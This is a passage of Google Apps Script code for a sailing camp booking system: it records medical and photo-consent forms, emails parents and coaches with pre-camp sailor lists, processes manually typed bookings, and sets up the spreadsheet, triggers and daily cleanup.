       <p>Type the date into <em>Sailors &gt; medical_date</em> for the right sailor (and Y in image_consent if they ticked consent).</p>`);
    return null;
  }
  const wasDone = medicalDone_(x, s);
  const when = a.when || new Date();
  if (wasDone && new Date(x.medical_date) >= when) return x; // already recorded
  update_('Sailors', x._row, { medical_date: when, image_consent: a.consent ? 'Y' : 'N' });
  if (!wasDone && !noEmails) sendMedicalReceipt_(x, a, s);
  return x;
}

function sendMedicalReceipt_(x, a, s) {
  const parent = rows_('Parents').find(p => p.email === x.parent_email) || {};
  const html = emailWrap_(`
    <p>Hi ${esc_(String(parent.name || '').split(' ')[0] || 'there')},</p>
    <p>Thanks, we've received the <strong>medical &amp; image release form for ${esc_(x.first_name)} ${esc_(x.surname)}</strong>. It covers every camp this season, so you won't be asked again until next season.</p>
    <p>Photo &amp; video consent: <strong>${a.consent ? 'given' : 'not given'}</strong>.</p>
    <p>If anything changes (a new injury, medication or contact number), just reply to this email or fill the form in again.</p>
    <p><a href="${esc_((s.site_url || '') + 'account/')}">See your bookings</a></p>`, s);
  sendMail_(x.parent_email, `Medical & image release form received: ${x.first_name} ${x.surname}`, html, s);
  notifyAdmins_(s, `Medical form received: ${x.first_name} ${x.surname}`,
    `<p>Medical &amp; image release form received for <strong>${esc_(x.first_name)} ${esc_(x.surname)}</strong> (${esc_(x.parent_email)}). Photo consent: ${a.consent ? 'Y' : 'N'}.</p>`);
}

/* Copies to James and Kai (Booking settings ▸ notify_emails). Never throws: the booking or form is already saved,
 * so a bad address or a full mail quota must not turn a good booking into an error for the parent. */
function notifyAdmins_(s, subject, html, replyTo) {
  const admins = String(s.notify_emails || '').split(/[,;\s]+/).filter(a => /^[^@\s]+@[^@\s]+\.[^@\s]+$/.test(a));
  if (!admins.length) { console.warn('notify_emails is blank: no admin copy sent for "' + subject + '"'); return; }
  const opts = { to: admins.join(','), subject, htmlBody: html, name: s.sender_name || 'Beyond the Shift' };
  if (replyTo) opts.replyTo = replyTo;
  try { MailApp.sendEmail(opts); } catch (e) { console.error('Admin email failed: ' + e); }
}

/* Run from the editor to check James and Kai both get the new-booking alert. */
function testNotify() {
  const s = settings_();
  notifyAdmins_(s, 'BTS booking alert test', '<p>If you can read this, new-booking alerts reach you.</p><p>Sent to: '
    + esc_(s.notify_emails || '(blank)') + '</p>');
}

/* Installable trigger: the medical form was submitted (form trigger, or spreadsheet trigger on the linked tab). */
function onMedicalSubmit(e) {
  const s = settings_();
  // Spreadsheet trigger: this spreadsheet also holds other forms' responses, so only react to the medical tab.
  const tab = e && e.range && e.range.getSheet().getName();
  if (tab && tab !== (s.medical_tab || 'Medical responses')) return;
  const a = medicalAnswers_(e, s);
  withLock_(() => recordMedical_(a, s, rows_('Sailors'), false));
}

/* Run from the editor: reads every response to both medical forms since season_start and marks any sailor not yet done.
 * Parents get a receipt email. The daily campCheck does the same without emails, which picks up families who filled in
 * the form before they made an account. */
function syncMedical() { return syncMedical_(false); }

function syncMedical_(noEmails) {
  const s = settings_();
  const forms = medicalForms_(s);
  if (!forms.length) throw new Error('Set medical_form_id in Booking settings first (the form editor URL, .../forms/d/<id>/edit).');
  const answers = [];
  forms.forEach(f => f.getResponses(seasonStart_(s)).forEach(r => answers.push(medicalAnswers_(r, s))));
  answers.sort((a, b) => a.when - b.when); // oldest first, so the newest answer is the one that stays
  let n = 0;
  withLock_(() => {
    let sailors = rows_('Sailors');
    answers.forEach(a => {
      const x = medicalMatch_(a, sailors);
      if (!x || (x.medical_date && a.when - new Date(x.medical_date) < 60000)) return; // no match, or already recorded
      if (!medicalDone_(x, s)) n++;
      recordMedical_(a, s, sailors, true, noEmails);
      sailors = rows_('Sailors');
    });
  });
  console.log(`syncMedical: ${n} sailor(s) newly marked as done`);
  return n;
}

function seasonStart_(s) { return s.season_start ? new Date(s.season_start) : new Date(0); }

/* Run from the editor when a medical form doesn't tick: changes nothing, just prints (View > Logs / Execution log)
 * whether each form opens, whether its submit trigger exists, its question titles, and for the latest
 * responses which name was read and which sailor (if any) it matched. */
function checkMedical() {
  const s = settings_();
  const out = [];
  const sailors = rows_('Sailors');
  const trig = ScriptApp.getProjectTriggers().filter(t => t.getHandlerFunction() === 'onMedicalSubmit');
  out.push('Name question setting (medical_q_sailor): "' + (s.medical_q_sailor || 'Sailors full name') + '"');
  out.push('Sailors in the sheet: ' + sailors.map(x => x.first_name + ' ' + x.surname + (medicalDone_(x, s) ? ' [done]' : '')).join(', '));
  MEDICAL_FORMS.forEach(key => {
    let form;
    out.push('', '--- ' + key + ' ---');
    try { form = openForm_(s[key]); } catch (err) { out.push('CANNOT OPEN THE FORM: ' + err.message + ' (the account running this script needs edit access to the form)'); return; }
    if (!form) { out.push(key + ' is blank in Booking settings.'); return; }
    out.push('Form: ' + form.getTitle() + ' (' + form.getId() + ')');
    out.push(trig.some(t => String(t.getTriggerSourceId()) === form.getId()) ? 'Submit trigger: ON THE FORM (good)' : '  !! No trigger on the form: run setupMedical.');
    out.push('Questions: ' + form.getItems().map(i => '"' + i.getTitle() + '"').join(' | '));
    const since = seasonStart_(s), resp = form.getResponses(since);
    out.push('Responses since ' + iso_(since) + ': ' + resp.length + '. Latest 8:');
    resp.slice(-8).forEach(r => {
      const a = medicalAnswers_(r, s), x = medicalMatch_(a, sailors);
      out.push('  ' + Utilities.formatDate(r.getTimestamp(), TZ, 'd MMM HH:mm') + '  name read: "' + a.name + '"  consent: ' + a.consent +
        '  -> ' + (x ? 'matches ' + x.first_name + ' ' + x.surname : 'NO SINGLE MATCH (needs exactly one sailor with that full name)'));
    });
  });
  console.log(out.join('\n'));
}

const MEDICAL_FORMS = ['medical_form_id', 'medical_form_id_2'];

/* A form from its id or its editor URL (.../forms/d/<id>/edit). Null when blank. */
function openForm_(value) {
  const raw = String(value || '').trim();
  if (!raw) return null;
  const m = raw.match(/\/forms\/d\/(?!e\/)([\w-]{20,})/);
  return FormApp.openById(m ? m[1] : raw);
}

/* The medical forms that are filled in on Booking settings. */
function medicalForms_(s) {
  return MEDICAL_FORMS.map(key => openForm_(s[key])).filter(Boolean);
}

/* Run once from the editor after filling in medical_form_id_2: watches both forms and turns on the daily camp check.
 * Touches nothing else (setup calls it too). Safe to run again: it replaces its own triggers. */
function setupMedical() {
  const forms = medicalForms_(settings_()); // first, so a wrong link stops here with the old triggers still in place
  ScriptApp.getProjectTriggers().forEach(t => { if (['onMedicalSubmit', 'campCheck'].includes(t.getHandlerFunction())) ScriptApp.deleteTrigger(t); });
  ScriptApp.newTrigger('onMedicalSubmit').forSpreadsheet(ss_()).onFormSubmit().create();
  forms.forEach(f => ScriptApp.newTrigger('onMedicalSubmit').forForm(f).onFormSubmit().create());
  ScriptApp.newTrigger('campCheck').timeBased().everyDays(1).atHour(7).nearMinute(30).inTimezone(TZ).create();
  console.log('Watching ' + forms.length + ' medical form(s): ' + forms.map(f => f.getTitle()).join(', '));
  return forms.length;
}

/* ---------------- Camp email: who is coming and what needs a coach's attention ---------------- */
/* James, 30 Dec 2026. 7 days before a camp and again the day before, camp_email (blank = master_emails) gets the sailors
 * on it (Online bookings + Kai's own Bookings tab), any medical form answer that isn't a plain "none", anyone who
 * didn't answer "Yes I confirm", and who still has no form. The answers go in the email only: never in the sheet, the site or the logs. */
const CAMP_EMAIL_DAYS = [7, 1];
const KAI_TAB = 'Bookings'; // Kai's own tracker, not our Online bookings

/* Daily trigger. */
function campCheck() {
  const s = settings_();
  try { syncMedical_(true); } catch (err) { console.error('campCheck, medical catch-up: ' + err); }
  const props = PropertiesService.getScriptProperties(), today = iso_(new Date());
  rows_('Camps').filter(c => c.camp_id && c.start).forEach(c => {
    const left = Math.round((Date.parse(iso_(c.start)) - Date.parse(today)) / 86400000);
    const due = CAMP_EMAIL_DAYS.filter(d => left >= 0 && left <= d);
    const key = d => `CAMPMAIL_${c.camp_id}_${iso_(c.start)}_${d}`;
    if (!due.some(d => !props.getProperty(key(d)))) return;
    try {
      if (campEmail_(c, left, s)) due.forEach(d => props.setProperty(key(d), today));
    } catch (err) {
      console.error('Camp email for ' + c.camp_id + ' failed: ' + err); // tried again tomorrow
      notifyAdmins_({ notify_emails: s.camp_email || s.master_emails, sender_name: s.sender_name }, 'Camp email failed: ' + c.title, `<p>The sailor list for ${esc_(c.title)} could not be sent: ${esc_(String(err))}</p>`);
    }
  });
}

/* Run from the editor: sends the email for the next camp now, to the same people, whatever the date. */
function testCampEmail() {
  const s = settings_(), today = iso_(new Date());
  const next = rows_('Camps').filter(c => c.camp_id && c.start && iso_(c.start) > today)
    .sort((a, b) => iso_(a.start) < iso_(b.start) ? -1 : 1).find(c => campSailors_(c).list.length);
  if (!next) { console.log('No coming camp has any sailors yet.'); return; }
  campEmail_(next, Math.round((Date.parse(iso_(next.start)) - Date.parse(today)) / 86400000), s);
  console.log('Sent the email for ' + next.title);
}

/* Returns false when there is nobody on the camp and it isn't open (a camp that was dropped). */
function campEmail_(camp, days, s) {
  const to = String(s.camp_email || s.master_emails || '').split(/[,;\s]+/).filter(a => /^[^@\s]+@[^@\s]+\.[^@\s]+$/.test(a));
  if (!to.length) throw new Error('camp_email and master_emails are both blank in Booking settings');
  const { list, kaiFound } = campSailors_(camp);
  if (!list.length && !yes_(camp.open)) return false;
  const people = campForms_(list, camp, s);
  const flagged = people.filter(p => p.flags.length), admin = people.filter(p => p.admin.length);
  const when = days <= 0 ? 'starts today' : days === 1 ? 'starts tomorrow' : `starts in ${days} days`;
  const item = (p, lines) => `<li style="margin:0 0 12px"><strong>${esc_(p.name)}</strong>${lines.map(l => `<br>${l}`).join('')}</li>`;
  const h = t => `<h2 style="font-size:16px;margin:24px 0 8px">${t}</h2>`;
  const ul = x => `<ul style="padding-left:20px;margin:0">${x}</ul>`;
  const html = `<div style="font-family:Arial,Helvetica,sans-serif;font-size:15px;line-height:1.5;color:#13202b;max-width:600px">
    <p style="font-weight:700;font-size:18px;margin:0">${esc_(camp.title)} ${when}</p>
    <p style="margin:0">${esc_(niceDate_(camp.start))} to ${esc_(niceDate_(camp.end))}, ${esc_(camp.venue)}</p>
    ${h('Needs your attention')}
    ${flagged.length ? ul(flagged.map(p => item(p, p.flags)).join('')) : `<p style="margin:0">${people.some(p => p.form) ? 'Nothing in the forms we have.' : 'No forms to read yet.'}</p>`}
    ${admin.length ? h('Forms to sort') + ul(admin.map(p => item(p, p.admin)).join('')) : ''}
    ${h(`Sailors (${people.length})`)}
    ${['4', '6', '7', ''].map(rig => { const g = people.filter(p => p.rig === rig);
      return g.length ? `<p style="margin:0 0 4px"><strong>${rig ? 'ILCA ' + rig : 'Boat not known'}</strong></p>${ul(g.map(p => `<li>${esc_(p.name)}${p.note ? ` <span style="color:#5b6b78">(${esc_(p.note)})</span>` : ''}</li>`).join(''))}<br>` : ''; }).join('')}
    ${kaiFound ? '' : `<p>No heading with these dates was found on Kai's Bookings tab, so anyone only listed there is missing.</p>`}
    <p style="font-size:12px;color:#5b6b78;border-top:1px solid #dde3e8;padding-top:12px">This email holds private medical details. Please don't forward it.</p></div>`;
  MailApp.sendEmail({ to: to.join(','), name: s.sender_name || 'Beyond the Shift', htmlBody: html,
    subject: `${camp.title} ${when}: ${people.length} sailor${people.length === 1 ? '' : 's'}, ${flagged.length} to check` });
  return true;
}

/* Everyone on a camp: { list: [{ name, rig, note, dob }], kaiFound }. A sailor in both places is listed once. */
function campSailors_(camp) {
  const byId = byId_(rows_('Sailors'), 'sailor_id');
  const list = rows_('Bookings').filter(b => b.camp_id === camp.camp_id && ACTIVE(b.status)).map(b => {
    const x = byId[b.sailor_id] || {};
    return { name: String(b.sailor_name), rig: String(x.rig || ''), dob: x.dob || '', note: /^(paid|confirmed)$/i.test(b.status) ? '' : String(b.status) };
  });
  const online = list.slice();
  const kai = kaiSailors_(camp);
  (kai || []).forEach(k => {
    const hits = online.filter(o => nameMatch_(k.name, o.name));
    const o = hits.length === 1 ? hits[0] : null;
    if (o) { o.note = o.note.toLowerCase() === k.note.toLowerCase() ? o.note : [o.note, k.note].filter(Boolean).join(', '); o.rig = o.rig || k.rig; }
    else list.push(k);
  });
  return { list, kaiFound: !!kai };
}

/* Kai's tab: a heading with the camp's dates in column B ("Poole YC 13-14 Feb (£180)"), then ILCA4 / ILCA6 and one sailor
 * per row, until the next heading. Null when no heading has this camp's dates. */
function kaiSailors_(camp) {
  const sh = ss_().getSheetByName(KAI_TAB);
  if (!sh) return null;
  const rows = sh.getRange(1, 1, sh.getLastRow(), 4).getDisplayValues().map(r => r.map(v => String(v).trim()));
  const months = ['jan', 'feb', 'mar', 'apr', 'may', 'jun', 'jul', 'aug', 'sep', 'oct', 'nov', 'dec'];
  const group = v => /^(ilca\s*\d|boys|girls)\b/i.test(v);
  const dates = (r, i) => {
    const m = !r[0] && r[1].match(/(\d{1,2})(?:\s+([a-z]{3})[a-z]*)?\s*[-–]\s*(\d{1,2})\s+([a-z]{3})/i);
    if (!m || !rows.slice(i + 1, i + 4).some(x => group(x[1]))) return '';
    const to = months.indexOf(m[4].toLowerCase()), from = m[2] ? months.indexOf(m[2].toLowerCase()) : to;
    return to < 0 || from < 0 ? '' : [from + 1, +m[1], to + 1, +m[3]].join('-');
  };
  const want = [camp.start, camp.end].map(d => iso_(d).split('-').slice(1).map(Number).join('-')).join('-');
  const at = rows.findIndex((r, i) => dates(r, i) === want);
  if (at < 0) return null;
  const out = [];
  let rig = '';
  for (let i = at + 1; i < rows.length && !dates(rows[i], i); i++) {
    const v = rows[i][1];
    if (group(v)) { rig = (v.match(/ilca\s*(\d)/i) || [])[1] || ''; continue; }
    if (!v) continue;
    const name = v.replace(/[(\d].*$/, '').trim(); // "Sam Smith (20-22)", "Sam 27th and 30th"
    if (!name) continue;
    const pay = /^paid\s*(\((james|kai)\))?$/i.test(rows[i][2]) ? '' : rows[i][2] || 'no payment note';
    out.push({ name, rig, dob: '', note: [v.slice(name.length).replace(/[()]/g, '').trim(), pay].filter(Boolean).join(', ') });
  }
  return out;
}

/* Two typed names for the same person? 2 = same name, 1 = probably (Josh/Joshua, a middle name, one letter out, or only
 * a first name), 0 = no. */
function nameMatch_(a, b) {
  if (norm_(a) && norm_(a) === norm_(b)) return 2;
  const words = v => String(v).trim().split(/\s+/).map(norm_).filter(Boolean);
  const x = words(a), y = words(b);
  if (!x.length || !y.length) return 0;
  const short = x[0].length < y[0].length ? x[0] : y[0], long = short === x[0] ? y[0] : x[0];
  if (!(long === short || (short.length >= 3 && long.startsWith(short)) || (short.length >= 5 && oneLetterOut_(short, long)))) return 0;
  if (x.length === 1 || y.length === 1) return x[0] === y[0] ? 1 : 0;
  const s1 = x[x.length - 1], s2 = y[y.length - 1];
  return s1 === s2 || (Math.min(s1.length, s2.length) >= 5 && oneLetterOut_(s1, s2)) ? 1 : 0;
}
function oneLetterOut_(a, b) {
  if (Math.abs(a.length - b.length) > 1) return false;
  let i = 0; while (i < a.length && a[i] === b[i]) i++;
  return a.slice(i + 1) === b.slice(i + 1) || a.slice(i) === b.slice(i + 1) || a.slice(i + 1) === b.slice(i);
}
/* "Sam and Alex Smith" -> ["Sam Smith", "Alex Smith"] */
function namesIn_(v) {
  const parts = String(v).split(/\s+(?:and|&)\s+|\s*[,&]\s*/i).map(p => p.trim()).filter(Boolean);
  const last = (parts[parts.length - 1] || '').split(/\s+/);
  return parts.map(p => (/\s/.test(p) || last.length < 2 ? p : p + ' ' + last[last.length - 1]));
}

/* Adds to each sailor: form (true/false), flags (HTML lines a coach should read) and admin (form problems). */
function campForms_(list, camp, s) {
  const all = [];
  MEDICAL_FORMS.forEach(key => { const f = openForm_(s[key]); if (f) f.getResponses(seasonStart_(s)).forEach(r => all.push(readForm_(r, s, key === 'medical_form_id_2'))); });
  all.sort((a, b) => b.when - a.when); // newest first
  return list.map(p => {
    const flags = [], admin = [];
    let hits = all.map(r => ({ r, m: Math.max(0, ...r.names.map(n => nameMatch_(p.name, n))) })).filter(x => x.m);
    if (hits.some(x => x.m === 2)) hits = hits.filter(x => x.m === 2);
    const given = [...new Set(hits.map(x => x.r.name))];
    const who = [];
    hits.forEach(x => x.r.names.forEach(n => { if (nameMatch_(p.name, n) && !who.some(w => nameMatch_(w, n))) who.push(n); }));
    if (!hits.length) admin.push('No medical form found this season.');
    else if (who.length > 1) admin.push(`Could be any of these forms, so none was read: ${esc_(given.join(', '))}.`);
    const mine = who.length > 1 ? [] : hits.map(x => x.r);
    if (mine.length) {
      const day = r => Utilities.formatDate(r.when, TZ, 'd MMM');
      const seen = {};
      mine.forEach((r, i) => r.notes.forEach(n => { // older answers stay in: an asthma note doesn't lapse because a later form left it out
        const k = norm_(n.text);
        if (seen[k]) return;
        seen[k] = true;
        flags.push(`${n.label}: “${esc_(n.text)}”${i ? ` (from an earlier form, ${day(r)})` : ''}`);
      }));
      if (mine[0].unconfirmed) flags.push(mine[0].unconfirmed);
      if (mine[0].blankMedical) admin.push('Left the medical question blank.');
      if (mine[0].blankContact) admin.push('No emergency contact name or number.');
      if (hits[0].m < 2) admin.push(`Form is under “${esc_(given.join('”, “'))}”. Please check that is the same sailor.`);
      if (mine[0].names.length > 1) admin.push('One form was filled in for more than one sailor, so check who each answer is about.');
      if (mine[0].ownWording && isUnder18_(p.dob, camp.start)) admin.push('Under 18, but the form was the old one worded for over 18s, so there is no parent permission on it.');
    }
    return Object.assign({}, p, { form: mine.length > 0, flags, admin });
  });
}

function isUnder18_(dob, on) {
  const d = iso_(dob).match(/^(\d{4})-(\d\d-\d\d)$/), c = iso_(on);
  return d ? `${+d[1] + 18}-${d[2]}` > c : false;
}

/* Form #2 said "I am medically fit", "I am happy to participate" until this moment; then it got the parents' wording. */
const FORM2_REWORDED = new Date('2026-12-30T19:38:00Z');

/* One response, reduced to what a coach needs to see. */
function readForm_(r, s, second) {
  const name = medicalAnswers_(r, s).name;
  const out = { name, names: namesIn_(name), ownWording: second && r.getTimestamp() < FORM2_REWORDED, when: r.getTimestamp(),
    notes: [], confirmed: false, blankMedical: true, blankContact: false };
  let contact = 0, other = '';
  r.getItemResponses().forEach(ir => {
    const title = ir.getItem().getTitle(), text = [].concat(ir.getResponse() || '').join(', ').trim();
    if (!text) return;
    if (/confirm the following/i.test(title)) { // one answer for the whole list: "Yes I confirm", or something typed under Other
      if (/^yes,? i confirm\W*$/i.test(text)) out.confirmed = true; else other = text;
    } else if (/emergency contact/i.test(title)) contact++;
    else if (/medical conditions|allerg/i.test(title)) {
      out.blankMedical = false;
      if (!saysNone_(text)) out.notes.push({ label: 'Medical', text });
    } else if (/anything else/i.test(title) && !saysNone_(text)) out.notes.push({ label: 'Anything else', text });
  });
  out.unconfirmed = out.confirmed ? '' : other ? `Did not answer “Yes I confirm” (risks, fitness, photos, swimming). Wrote: “${esc_(other)}”`
    : 'Left the “Please confirm the following” question blank (risks, fitness, photos, swimming).';
  out.blankContact = contact < 2;
  return out;
}

/* True only for a plain "none", "N/A", "No medical conditions or allergies"... Anything it isn't sure about counts as an
 * answer worth reading, so a real condition is never hidden. */
function saysNone_(text) {
  const clauses = String(text).toLowerCase().replace(/n\s*[/.]\s*a\b\.?/g, 'na').split(/[.,;!\n]+/).map(c => c.replace(/[^a-z\s]/g, ' ').replace(/\s+/g, ' ').trim());
  if (/\d/.test(text)) return false;
  return clauses.filter(Boolean).every(c =>
    /^((i|he|she|they|we) (have|has) )?(no|none|nil|na|nope|nothing|not applicable)( (known|medical|physical|current|recent|conditions?|issues?|problems?|allerg(y|ies)|injur(y|ies)|limitations?|medications?|concerns?|other|else|or|to (report|declare|add|note)|of note|that i know of|at present|currently|thanks|thank you))*$/.test(c)
    || /^no medications? will be (brought|taken)( to camp)?$/.test(c) || /^(thanks|thank you)$/.test(c));
}

/* ---------------- Manual bookings (typed in by James or Kai) ---------------- */
/* For bookings that come in by WhatsApp, phone or the old Google Form (James, 1 Dec 2026). Type one row per sailor on the
 * "Manual bookings" tab, then BTS bookings ▸ Send emails for new manual bookings. Each parent gets the normal booking
 * email (bank details, references, due date, medical form link); the sailors go into Online bookings like a website
 * booking, so payment tracking and places left work the same. Siblings on the same camp share one email.
 * A row is only ever sent once: the script fills in "sent", and rows with "sent" filled in are skipped. */
function onOpenMenu() {
  SpreadsheetApp.getUi().createMenu('BTS bookings')
    .addItem('Send emails for new manual bookings', 'sendManualBookings')
    .addToUi();
}

function sendManualBookings() {
  const ui = SpreadsheetApp.getUi();
  const s = settings_();
  const todo = rows_('Manual').filter(r => !String(r.sent) && (r.parent_email || r.sailor_first_name));
  if (!todo.length) { ui.alert('Nothing to send', 'Every row on the Manual bookings tab is already sent.', ui.ButtonSet.OK); return; }
  const camps = byId_(rows_('Camps').filter(c => c.camp_id), 'camp_id');
  const problems = [];
  todo.forEach(r => {
    const at = `Row ${r._row}`;
    try { r.parent_email = cleanEmail_(r.parent_email); } catch (e) { problems.push(`${at}: the parent email looks wrong`); }
    if (!String(r.parent_name).trim()) problems.push(`${at}: parent name missing`);
    if (!String(r.sailor_first_name).trim() || !String(r.sailor_surname).trim()) problems.push(`${at}: sailor first name or surname missing`);
    if (!camps[r.camp_id]) problems.push(`${at}: choose a camp in camp_id`);
  });
  if (problems.length) { ui.alert('Please fix these first (nothing was sent)', problems.join('\n'), ui.ButtonSet.OK); return; }

  const groups = {};
  todo.forEach(r => { const k = r.parent_email + '|' + r.camp_id; (groups[k] = groups[k] || []).push(r); });
  const list = Object.values(groups).map(g => `• ${g[0].parent_name} (${g[0].parent_email}): ${g.map(r => String(r.sailor_first_name).trim()).join(' and ')}, ${camps[g[0].camp_id].title}`);
  const ok = ui.alert('Send booking emails?', `${list.join('\n')}\n\nEach parent gets the normal booking email with bank details, references and the payment due date.`, ui.ButtonSet.YES_NO);
  if (ok !== ui.Button.YES) return;

  const stamp = () => Utilities.formatDate(new Date(), TZ, 'd MMM yyyy HH:mm');
  const report = [];
  Object.values(groups).forEach(g => {
    let result;
    try {
      result = withLock_(() => manualBook_(g, camps[g[0].camp_id]));
    } catch (err) {
      g.forEach(r => update_('Manual', r._row, { notes: 'Not booked: ' + err.message }));
      report.push(`${g[0].parent_email}: NOT booked (${err.message})`);
      return;
    }
    let mailed = false;
    if (result.created.length) {
      try { sendBookingEmails_(result, s); mailed = true; } catch (err) { console.error('Manual booking email failed', err); }
    }
    g.forEach(r => update_('Manual', r._row, r._booking
      ? { sent: (mailed ? 'Sent ' : 'Booked, EMAIL FAILED ') + stamp(), references: r._booking.reference }
      : { sent: 'Skipped ' + stamp(), notes: r._skip || '' }));
    report.push(`${g[0].parent_email}: ${result.created.map(b => b.reference).join(', ') || 'nothing new'}${result.created.length && !mailed ? ' (email FAILED, send by hand)' : ''}`);
  });
  CacheService.getScriptCache().remove('camps'); // places left changed
  ui.alert('Done', report.join('\n'), ui.ButtonSet.OK);
}

/* Adds the parent and sailors if they are new, then the bookings. Same price, late fee, due date and reference rules as book_. */
function manualBook_(group, camp) {
  const email = group[0].parent_email;
  let parent = rows_('Parents').find(p => p.email === email);
  if (!parent) {
    parent = { email, name: text_(group[0].parent_name, 80), phone: text_(group[0].parent_phone, 30), emergency_name: '', emergency_phone: '', created: new Date() };
    append_('Parents', parent);
  }
  const sailors = rows_('Sailors').filter(x => x.parent_email === email);
  let bookings = rows_('Bookings');
  const created = [];
  group.forEach(r => {
    const first = text_(r.sailor_first_name, 40), sur = text_(r.sailor_surname, 40);
    let sailor = sailors.find(x => norm_(x.first_name) === norm_(first) && norm_(x.surname) === norm_(sur));
    if (!sailor) {
      sailor = { sailor_id: 'S' + shortId_(), parent_email: email, first_name: first, surname: sur, dob: '', rig: String(r.rig || '').replace(/\D/g, ''),
        sail_number: '', club: '', image_consent: '', show_on_list: 'N', medical_date: '', created: new Date() };
      append_('Sailors', sailor);
      sailors.push(sailor);
    }
    if (bookings.some(b => b.camp_id === camp.camp_id && b.sailor_id === sailor.sailor_id && ACTIVE(b.status))) { r._skip = `${first} is already booked on this camp`; return; }
    const t = terms_(camp, new Date());
    const b = {
      booking_id: 'B' + shortId_(), created: new Date(), parent_email: email, sailor_id: sailor.sailor_id, sailor_name: `${first} ${sur}`,
      camp_id: camp.camp_id, camp_title: camp.title, amount: Number(camp.price || 0) + t.fee, late_fee_applied: t.fee ? 'Y' : 'N',
      reference: reference_(camp, sailor, bookings), payment_due: t.due,
      status: placesLeft_(camp, bookings) > 0 ? 'Awaiting payment' : 'Waitlist', admin_notes: 'Typed in by hand (Manual bookings tab)',
    };
    append_('Bookings', b);
    bookings = bookings.concat([b]);
    created.push(b);
    r._booking = b;
  });
  return { camp, parent, sailors, created };
}

/* ---------------- Admin: one-off setup and housekeeping ---------------- */

/* Run once from the Apps Script editor (choose "setup" ▸ Run). Safe to run again: it never deletes data. */
function setup() {
  const props = PropertiesService.getScriptProperties();
  let createdNow = false;
  if (!BOOKINGS_SHEET_ID && !SpreadsheetApp.getActiveSpreadsheet() && !props.getProperty('SHEET_ID')) {
    props.setProperty('SHEET_ID', SpreadsheetApp.create('BTS Bookings').getId());
    createdNow = true;
  }
  const book = ss_();
  book.setSpreadsheetTimeZone(TZ);
  Object.keys(TABS).forEach(name => {
    let sh = sh_(name);
    if (!sh) sh = book.insertSheet(SHEET_NAMES[name]);
    if (sh.getLastRow() === 0) {
      sh.getRange(1, 1, 1, TABS[name].length).setValues([TABS[name]]).setFontWeight('bold').setBackground('#e8eef3');
      sh.setFrozenRows(1);
    } else {
      // Add any new columns (e.g. signups_offline, second_group, waitlist on Camps) to the end of an existing tab.
      const have = sh.getRange(1, 1, 1, sh.getLastColumn()).getValues()[0];
      const missing = TABS[name].filter(k => have.indexOf(k) < 0);
      if (missing.length) sh.getRange(1, have.length + 1, 1, missing.length).setValues([missing]).setFontWeight('bold').setBackground('#e8eef3');
    }
  });
  // In a sheet setup just created, remove the empty default tab ("Sheet1" or its name in another language).
  // Never touches tabs in an existing spreadsheet.
  const ours = new Set(Object.values(SHEET_NAMES));
  if (createdNow) book.getSheets().filter(sh => !ours.has(sh.getName()) && sh.getLastRow() === 0).forEach(sh => book.deleteSheet(sh));

  // Plain-text columns (keeps leading zeros on phones, sort codes and account numbers)
  textCols_('Parents', ['email', 'name', 'phone', 'emergency_name', 'emergency_phone']);
  textCols_('Sailors', ['sailor_id', 'parent_email', 'first_name', 'surname', 'dob', 'rig', 'sail_number', 'club', 'image_consent', 'show_on_list']);
  textCols_('Settings', ['key', 'value', 'notes']);
  textCols_('Codes', ['email', 'code_hash']);
  textCols_('Sessions', ['token_hash', 'email']);
  textCols_('Bookings', ['booking_id', 'parent_email', 'sailor_id', 'reference']);
  textCols_('Camps', ['camp_id', 'ref_code']);
  textCols_('Manual', ['parent_name', 'parent_email', 'parent_phone', 'sailor_first_name', 'sailor_surname', 'rig', 'camp_id', 'references']);
  textCols_('Reminders', ['email', 'lists', 'status', 'page', 'token']);
  dateTimeCols_('Reminders', ['created', 'updated', 'last_sent']);
  dropdown_('Reminders', 'status', ['Active', 'Unsubscribed']);
  dateCols_('Camps', ['start', 'end', 'booking_deadline']);
  dateCols_('Bookings', ['payment_due']);
  dateTimeCols_('Bookings', ['created']);
  dateTimeCols_('Sailors', ['medical_date', 'created']);

  // Dropdowns
  dropdown_('Bookings', 'status', STATUSES);
  dropdown_('Camps', 'open', ['Y', 'N']);
  dropdown_('Camps', 'second_group', ['Y', 'N']);
  dropdown_('Camps', 'waitlist', ['Y', 'N']);
  dropdown_('Manual', 'rig', ['4', '6', '7']);
  // camp_id on Manual bookings: a dropdown of whatever is in the Camps tab, so new camps appear without re-running setup.
  colRange_('Manual', 'camp_id').setDataValidation(SpreadsheetApp.newDataValidation()
    .requireValueInRange(colRange_('Camps', 'camp_id'), true).setAllowInvalid(false).build());

  // Colour the status column
  const bsh = sh_('Bookings');
  const col = TABS.Bookings.indexOf('status') + 1;
  const rng = bsh.getRange(2, col, bsh.getMaxRows() - 1, 1);
  const colours = { 'Awaiting payment': '#fff4e5', Paid: '#e3f1ff', Confirmed: '#e6f4ea', Waitlist: '#f3e8fd', Cancelled: '#eeeeee' };
  bsh.setConditionalFormatRules(Object.keys(colours).map(k =>
    SpreadsheetApp.newConditionalFormatRule().whenTextEqualTo(k).setBackground(colours[k]).setRanges([rng]).build()));

  // Hide the sign-in housekeeping tabs
  ['Codes', 'Sessions'].forEach(n => sh_(n).hideSheet());

  seedSettings_();
  seedCamps_();

  // Triggers (recreated so there are never duplicates)
  ScriptApp.getProjectTriggers().forEach(t => {
    if (['cleanup', 'onOpenMenu', 'sendDeadlineReminders'].includes(t.getHandlerFunction())) ScriptApp.deleteTrigger(t);
  });
  ScriptApp.newTrigger('sendDeadlineReminders').timeBased().everyDays(1).atHour(9).nearMinute(0).inTimezone(TZ).create();
  ScriptApp.newTrigger('cleanup').timeBased().everyDays(1).atHour(3).create();
  ScriptApp.newTrigger('onOpenMenu').forSpreadsheet(book).onOpen().create(); // adds the "BTS bookings" menu
  if (!setupMedical()) console.warn('medical_form_id is blank: medical forms are only picked up if the form is linked to this spreadsheet.');

  console.log('Setup complete. Bookings sheet: ' + book.getUrl());
  return 'Setup complete';
}

/* Daily: remove expired sign-in codes and sessions. */
function cleanup() {
  const now = new Date();
  withLock_(() => ['Codes', 'Sessions'].forEach(name =>
    rows_(name).filter(r => !r.expires || new Date(r.expires) < now).reverse().forEach(r => deleteRow_(name, r._row))));
}

/* Send a sample booking email (first open camp, made-up sailor) to you only (the account running the script), using the
 * current Settings, to check the bank details and layout. Writes nothing to the sheet and alerts no admins. */
function testBookingEmail() {
  const me = Session.getEffectiveUser().getEmail();
  const s = settings_();
  const camp = rows_('Camps').find(c => c.camp_id && yes_(c.open));
  const sailor = { sailor_id: 'TEST', first_name: 'Test', surname: 'Sailor', medical_date: '' };
  const t = terms_(camp, new Date());
